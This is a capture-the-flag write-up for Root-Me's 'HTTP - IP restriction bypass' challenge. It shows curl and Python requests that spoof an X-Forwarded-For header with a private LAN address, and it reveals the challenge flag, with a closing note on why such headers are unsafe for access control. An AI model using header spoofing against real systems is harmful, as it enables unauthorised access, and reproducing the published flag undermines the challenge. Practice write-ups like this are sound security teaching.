---
title: "[Root-Me] Web - HTTP - IP restriction bypass"
date: 2026-12-21 13:05:00 +0100
categories: [Web, Root-Me]
tags: [root-me, web, web-server, http, headers, x-forwarded-for, curl]
image:
  path: /assets/post/root-me/icon.svg
  alt: Root-Me Logo
---

A write-up for the **HTTP - IP restriction bypass** challenge from [Root-Me](https://www.root-me.org/en/Challenges/Web-Server/HTTP-IP-restriction-bypass) (Web - Server category).

## HTTP - IP restriction bypass

**Goal**  
Opening the challenge page (`http://challenge01.root-me.org/web-serveur/ch68/`) informs us that the application is restricted to internal LAN users and rejects our public IP address. Our goal is to understand how the web server determines the client's IP address and verify whether it trusts a client-supplied HTTP proxy header.

**Background: The `X-Forwarded-For` header**  
When a web server sits behind a reverse proxy or load balancer, the TCP connection originates from the proxy's IP. Proxies therefore append the original client IP in the `X-Forwarded-For` HTTP header. If the backend blindly reads `X-Forwarded-For` without verifying that the request came from a trusted proxy, any client can set that header arbitrarily.

**Tools used**
- `curl` — send custom HTTP request headers
- Browser DevTools / HTTP proxy *(alternatives)*

**Solution**

1. **Test a loopback IP (`127.0.0.1`)**

   Sending `X-Forwarded-For: 127.0.0.1` changes the server's message:

   ```text
   $ curl -s -H "X-Forwarded-For: 127.0.0.1" http://challenge01.root-me.org/web-serveur/ch68/
   Your IP 127.0.0.1 do not belong to the LAN.
   ```

   This confirms two key facts:
   - The server **does** read `X-Forwarded-For` to identify the client IP.
   - It expects an **RFC 1918 private LAN address** (such as `192.168.x.x`, `10.x.x.x`, or `172.16.x.x`), not loopback `127.0.0.1`.

2. **Supply a private LAN IP**

   Retry with a private LAN IP such as `192.168.1.2`:

   ```text
   $ curl -s -H "X-Forwarded-For: 192.168.1.2" http://challenge01.root-me.org/web-serveur/ch68/
   ...
   Ip_$po0Fing
   ```

   The server accepts the request as coming from the internal LAN and reveals the flag: **`Ip_$po0Fing`**.

## Alternative Solutions

- **Python (`urllib.request`)**:
  ```python
  import urllib.request

  req = urllib.request.Request(
      "http://challenge01.root-me.org/web-serveur/ch68/",
      headers={"X-Forwarded-For": "192.168.1.2"},
  )
  print(urllib.request.urlopen(req).read().decode())
  ```
- **HTTP proxy or browser header extension**: Intercept the `GET /web-serveur/ch68/` request in an intercepting proxy (or add a custom request header rule) and include `X-Forwarded-For: 192.168.1.2`.

## Security Notes

- Never rely on client-controllable headers (`X-Forwarded-For`, `X-Real-IP`, `Client-IP`) for access control unless your reverse proxy strips incoming instances of those headers and your application explicitly trusts only known proxy IPs.

## Flag

> `Ip_$po0Fing`
{: .prompt-tip }
